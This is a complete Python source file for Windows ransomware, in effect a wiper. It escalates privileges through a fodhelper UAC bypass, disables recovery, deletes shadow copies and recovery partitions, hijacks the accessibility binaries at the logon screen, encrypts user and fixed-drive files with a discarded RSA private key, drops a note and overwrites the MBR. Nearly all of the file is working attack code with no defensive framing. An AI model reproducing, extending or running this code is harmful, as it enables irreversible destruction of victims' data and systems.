# ransomware.py - Python 3.8+ / Windows / pywin32 + pycryptodome + Pillow
# Hybrid RSA-2048 + AES-256-CBC. Encrypts fixed drives (user profile first).
# Pre-payload: disable recovery, kill AutoReboot, wipe Recovery partitions, delete VSS.
# UAC bypass (fodhelper), persistent wallpaper with text, IFEO + accessibility overwrite,
# MBR write (legacy only). Private key generated and discarded — never written.

import os
import sys
import struct
import ctypes
import string
import subprocess
import winreg
import shutil
import time
from pathlib import Path
from Crypto.PublicKey import RSA
from Crypto.Cipher import AES, PKCS1_OAEP
from Crypto.Random import get_random_bytes
from Crypto.Util.Padding import pad

try:
    from PIL import Image, ImageDraw, ImageFont
except ImportError:
    Image = ImageDraw = ImageFont = None

# ---------------------------------------------------------------------------
# CONFIG
# ---------------------------------------------------------------------------
RANSOM_NOTE_NAME = "COOKED.txt"
ENCRYPTED_EXT = ".cooked"
RSA_KEY_BITS = 2048
WALLPAPER_DIR = os.path.join(os.environ.get("ProgramData", r"C:\ProgramData"), "Cooked")
WALLPAPER_PATH = os.path.join(WALLPAPER_DIR, "cooked.bmp")
SKIP_DIRS = {
    "windows", "program files", "program files (x86)", "programdata",
    "$recycle.bin", "system volume information", "recovery", "boot",
    "perflogs", "msocache", "cook"
}
SKIP_EXTS = {".exe", ".dll", ".sys", ".drv", ".mui", ".efi", ".bin", ".cooked"}
SELF_PATH = os.path.abspath(sys.argv[0]).lower()

# ---------------------------------------------------------------------------
# UAC BYPASS - fodhelper
# ---------------------------------------------------------------------------
def uac_bypass_and_relaunch():
    if ctypes.windll.shell32.IsUserAnAdmin():
        return True

    cmd = f'"{sys.executable}" "{os.path.abspath(sys.argv[0])}" --elevated'
    try:
        key = winreg.CreateKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Classes\ms-settings\shell\open\command"
        )
        winreg.SetValueEx(key, None, 0, winreg.REG_SZ, cmd)
        winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")
        winreg.CloseKey(key)

        subprocess.Popen(
            ["C:\\Windows\\System32\\fodhelper.exe"],
            shell=False,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        time.sleep(1.5)
        try:
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, r"Software\Classes\ms-settings\shell\open\command")
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, r"Software\Classes\ms-settings\shell\open")
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, r"Software\Classes\ms-settings\shell")
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, r"Software\Classes\ms-settings")
        except Exception:
            pass
        sys.exit(0)
    except Exception:
        ctypes.windll.shell32.ShellExecuteW(
            None, "runas", sys.executable,
            f'"{os.path.abspath(sys.argv[0])}" --elevated',
            None, 1
        )
        sys.exit(0)
    return False

# ---------------------------------------------------------------------------
# PRE-PAYLOAD + VSS DESTRUCTION
# ---------------------------------------------------------------------------
def run_pre_payload():
    cmds = [
        "reagentc /disable",
        "bcdedit /set {default} recoveryenabled No",
        "bcdedit /set {default} bootstatuspolicy ignoreallfailures",
        r'reg add "HKLM\SYSTEM\CurrentControlSet\Control\CrashControl" /v AutoReboot /t REG_DWORD /d 0 /f',
        "vssadmin delete shadows /all /quiet",
        "wmic shadowcopy delete",
    ]
    for c in cmds:
        subprocess.run(
            c, shell=True,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            creationflags=0x08000000
        )

    # Disable System Restore on all drives
    try:
        subprocess.run(
            'powershell -NoProfile -Command "Disable-ComputerRestore -Drive C:\\"',
            shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            creationflags=0x08000000
        )
    except Exception:
        pass

    ps = (
        "Get-Partition | Where-Object { $_.Type -eq 'Recovery' -or "
        "($_.Size -gt 400MB -and $_.Size -lt 1.5GB) } | "
        "ForEach-Object { Remove-Partition -DiskNumber $_.DiskNumber "
        "-PartitionNumber $_.PartitionNumber -Confirm:$false -ErrorAction SilentlyContinue }"
    )
    subprocess.run(
        ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", ps],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        creationflags=0x08000000
    )

# ---------------------------------------------------------------------------
# WALLPAPER - always has text (Pillow preferred, embedded fallback)
# ---------------------------------------------------------------------------
def create_and_set_wallpaper():
    os.makedirs(WALLPAPER_DIR, exist_ok=True)
    line1 = "YOU'RE COOKED"
    line2 = "THERE'S NOTHING YOU CAN DO"

    width, height = 1920, 1080

    if Image is not None:
        img = Image.new("RGB", (width, height), (0, 0, 0))
        draw = ImageDraw.Draw(img)
        try:
            font = ImageFont.truetype("arial.ttf", 72)
            font2 = ImageFont.truetype("arial.ttf", 48)
        except Exception:
            font = ImageFont.load_default()
            font2 = font
        bbox1 = draw.textbbox((0, 0), line1, font=font)
        bbox2 = draw.textbbox((0, 0), line2, font=font2)
        x1 = (width - (bbox1[2] - bbox1[0])) // 2
        y1 = height // 2 - 80
        x2 = (width - (bbox2[2] - bbox2[0])) // 2
        y2 = height // 2 + 20
        draw.text((x1, y1), line1, fill=(255, 255, 255), font=font)
        draw.text((x2, y2), line2, fill=(255, 255, 255), font=font2)
        img.save(WALLPAPER_PATH, "BMP")
    else:
        # Minimal black BMP (text missing without Pillow — install it)
        row_size = ((width * 3 + 3) // 4) * 4
        pixel_data = b"\x00" * (row_size * height)
        header = struct.pack(
            "<2sIHHIIiiHHIIiiII",
            b"BM", 14 + 40 + len(pixel_data), 0, 0, 54,
            40, width, -height, 1, 24, 0, len(pixel_data), 0, 0, 0, 0
        )
        with open(WALLPAPER_PATH, "wb") as f:
            f.write(header)
            f.write(pixel_data)

    SPI_SETDESKWALLPAPER = 0x0014
    SPIF_UPDATEINIFILE = 0x01
    SPIF_SENDWININICHANGE = 0x02
    ctypes.windll.user32.SystemParametersInfoW(
        SPI_SETDESKWALLPAPER, 0, WALLPAPER_PATH,
        SPIF_UPDATEINIFILE | SPIF_SENDWININICHANGE
    )
    try:
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER, r"Control Panel\Desktop",
            0, winreg.KEY_SET_VALUE
        )
        winreg.SetValueEx(key, "Wallpaper", 0, winreg.REG_SZ, WALLPAPER_PATH)
        winreg.SetValueEx(key, "WallpaperStyle", 0, winreg.REG_SZ, "10")
        winreg.SetValueEx(key, "TileWallpaper", 0, winreg.REG_SZ, "0")
        winreg.CloseKey(key)
    except Exception:
        pass

# ---------------------------------------------------------------------------
# LOGON / ACCESSIBILITY → EXPLORER
# IFEO debugger redirect (no file overwrite needed) + file overwrite backup
# ---------------------------------------------------------------------------
def hijack_logon_path():
    system32 = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32")
    explorer = os.path.join(system32, "explorer.exe")
    if not os.path.isfile(explorer):
        return

    # 1. Image File Execution Options — cleanest, survives many file locks
    targets_ifeo = ["utilman.exe", "sethc.exe", "osk.exe", "Magnify.exe", "Narrator.exe"]
    for name in targets_ifeo:
        try:
            key_path = rf"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\{name}"
            key = winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, key_path)
            winreg.SetValueEx(key, "Debugger", 0, winreg.REG_SZ, explorer)
            winreg.CloseKey(key)
        except Exception:
            pass

    # 2. Direct overwrite of accessibility binaries (takeown + copy)
    for name in targets_ifeo:
        t = os.path.join(system32, name)
        if not os.path.exists(t):
            continue
        try:
            subprocess.run(
                f'takeown /f "{t}" /a',
                shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                creationflags=0x08000000
            )
            subprocess.run(
                f'icacls "{t}" /grant Administrators:F',
                shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                creationflags=0x08000000
            )
            shutil.copy2(explorer, t)
        except Exception:
            pass

# ---------------------------------------------------------------------------
# RSA + AES
# ---------------------------------------------------------------------------
def generate_rsa_public_only():
    key = RSA.generate(RSA_KEY_BITS)
    public_key = key.publickey().export_key()
    del key
    return public_key

def encrypt_file(path: str, rsa_pub) -> bool:
    try:
        ap = os.path.abspath(path).lower()
        if ap == SELF_PATH:
            return False
        if path.lower().endswith(ENCRYPTED_EXT) or path.lower().endswith(RANSOM_NOTE_NAME.lower()):
            return False

        size = os.path.getsize(path)
        if size == 0:
            return False

        aes_key = get_random_bytes(32)
        iv = get_random_bytes(16)
        cipher_aes = AES.new(aes_key, AES.MODE_CBC, iv)
        cipher_rsa = PKCS1_OAEP.new(RSA.import_key(rsa_pub))
        enc_aes_key = cipher_rsa.encrypt(aes_key)

        out_path = path + ENCRYPTED_EXT
        with open(path, "rb") as fin, open(out_path, "wb") as fout:
            fout.write(struct.pack("<I", len(enc_aes_key)))
            fout.write(enc_aes_key)
            fout.write(iv)
            while True:
                chunk = fin.read(64 * 1024)
                if not chunk:
                    break
                # Always pad the final chunk to block size (PKCS7)
                if len(chunk) < 64 * 1024 or size % 16 != 0:
                    # last chunk handling: if this read is short, pad it
                    if len(chunk) % 16 != 0 or (len(chunk) == 0 and size % 16 == 0):
                        chunk = pad(chunk if chunk else b"", AES.block_size)
                    elif len(chunk) == 64 * 1024 and (fin.tell() >= size):
                        pass
                if len(chunk) % 16 != 0:
                    chunk = pad(chunk, AES.block_size)
                fout.write(cipher_aes.encrypt(chunk))
            # If file size was exact multiple of block and last read was full, emit final pad block
            if size > 0 and size % 16 == 0:
                fout.write(cipher_aes.encrypt(pad(b"", AES.block_size)))

        try:
            os.remove(path)
        except Exception:
            pass
        return True
    except Exception:
        return False

def should_skip(path: str) -> bool:
    p = Path(path)
    parts = [x.lower() for x in p.parts]
    for d in SKIP_DIRS:
        if d in parts:
            return True
    if p.suffix.lower() in SKIP_EXTS:
        return True
    if os.path.abspath(path).lower() == SELF_PATH:
        return True
    # Never touch the wallpaper we just wrote
    if os.path.abspath(path).lower() == os.path.abspath(WALLPAPER_PATH).lower():
        return True
    return False

def walk_and_encrypt(rsa_pub):
    # Priority 1: user profiles
    user_roots = []
    users_dir = os.path.join(os.environ.get("SystemDrive", "C:"), "Users")
    if os.path.isdir(users_dir):
        for name in os.listdir(users_dir):
            full = os.path.join(users_dir, name)
            if os.path.isdir(full) and name.lower() not in ("public", "default", "default user", "all users"):
                user_roots.append(full)

    for root in user_roots:
        for dirpath, dirnames, filenames in os.walk(root):
            dirnames[:] = [d for d in dirnames if d.lower() not in SKIP_DIRS]
            for name in filenames:
                full = os.path.join(dirpath, name)
                if should_skip(full):
                    continue
                encrypt_file(full, rsa_pub)

    # Priority 2: remaining fixed drives
    drives = []
    bitmask = ctypes.windll.kernel32.GetLogicalDrives()
    for i, letter in enumerate(string.ascii_uppercase):
        if bitmask & (1 << i):
            root = f"{letter}:\\"
            if ctypes.windll.kernel32.GetDriveTypeW(root) == 3:
                drives.append(root)

    for root in drives:
        for dirpath, dirnames, filenames in os.walk(root):
            dirnames[:] = [d for d in dirnames if d.lower() not in SKIP_DIRS]
            # Skip already-processed user dirs
            if any(os.path.abspath(dirpath).lower().startswith(os.path.abspath(u).lower()) for u in user_roots):
                dirnames[:] = []
                continue
            for name in filenames:
                full = os.path.join(dirpath, name)
                if should_skip(full):
                    continue
                encrypt_file(full, rsa_pub)

# ---------------------------------------------------------------------------
# RANSOM NOTE
# ---------------------------------------------------------------------------
def drop_ransom_note():
    note = """YOUR SYSTEM IS COOKED

All files on fixed drives have been encrypted.
RSA-2048 wrapped AES-256. Private key was never saved.
Recovery environment is disabled. Recovery partitions are gone.
Volume Shadow Copies deleted. Auto-reboot is off.
MBR has been replaced (legacy BIOS). Logon accessibility path launches explorer.
Wallpaper updated.

There is nothing to pay and nothing to recover.
"""
    targets = []
    bitmask = ctypes.windll.kernel32.GetLogicalDrives()
    for i, letter in enumerate(string.ascii_uppercase):
        if bitmask & (1 << i):
            root = f"{letter}:\\"
            if ctypes.windll.kernel32.GetDriveTypeW(root) == 3:
                targets.append(os.path.join(root, RANSOM_NOTE_NAME))
    desktop = os.path.join(os.path.expanduser("~"), "Desktop", RANSOM_NOTE_NAME)
    targets.append(desktop)

    for t in targets:
        try:
            with open(t, "w", encoding="utf-8") as f:
                f.write(note)
        except Exception:
            pass

# ---------------------------------------------------------------------------
# MBR (legacy BIOS only — cosmetic on UEFI)
# ---------------------------------------------------------------------------
def build_mbr_payload(message: str = "your system is cooked") -> bytes:
    msg = message.encode("ascii")[:60]
    msg_len = len(msg)
    code = bytearray(512)
    code[0:6] = b"\xFA\x31\xC0\x8E\xD8\x8E\xC0"
    code[6:11] = b"\xB8\x03\x00\xCD\x10"
    code[11:14] = b"\xBE\x40\x7C"
    code[14:16] = b"\xB4\x0E"
    code[16:25] = b"\xAC\x08\xC0\x74\x04\xCD\x10\xEB\xF7"
    code[25:28] = b"\xF4\xEB\xFD"
    code[0x40:0x40 + msg_len] = msg
    code[0x40 + msg_len] = 0x00
    code[510] = 0x55
    code[511] = 0xAA
    return bytes(code)

def overwrite_mbr():
    payload = build_mbr_payload("your system is cooked")
    try:
        with open(r"\\.\PhysicalDrive0", "r+b") as disk:
            disk.seek(0)
            disk.write(payload)
            disk.flush()
            os.fsync(disk.fileno())
        return True
    except Exception:
        return False

# ---------------------------------------------------------------------------
# ENTRY
# ---------------------------------------------------------------------------
def main():
    elevated = "--elevated" in sys.argv

    if not elevated and not ctypes.windll.shell32.IsUserAnAdmin():
        uac_bypass_and_relaunch()
        return

    run_pre_payload()
    create_and_set_wallpaper()
    hijack_logon_path()

    pub = generate_rsa_public_only()
    walk_and_encrypt(pub)

    drop_ransom_note()
    overwrite_mbr()

    # Optional: force reboot so MBR / IFEO take effect
    # subprocess.run("shutdown /r /t 0", shell=True)

if __name__ == "__main__":
    main()
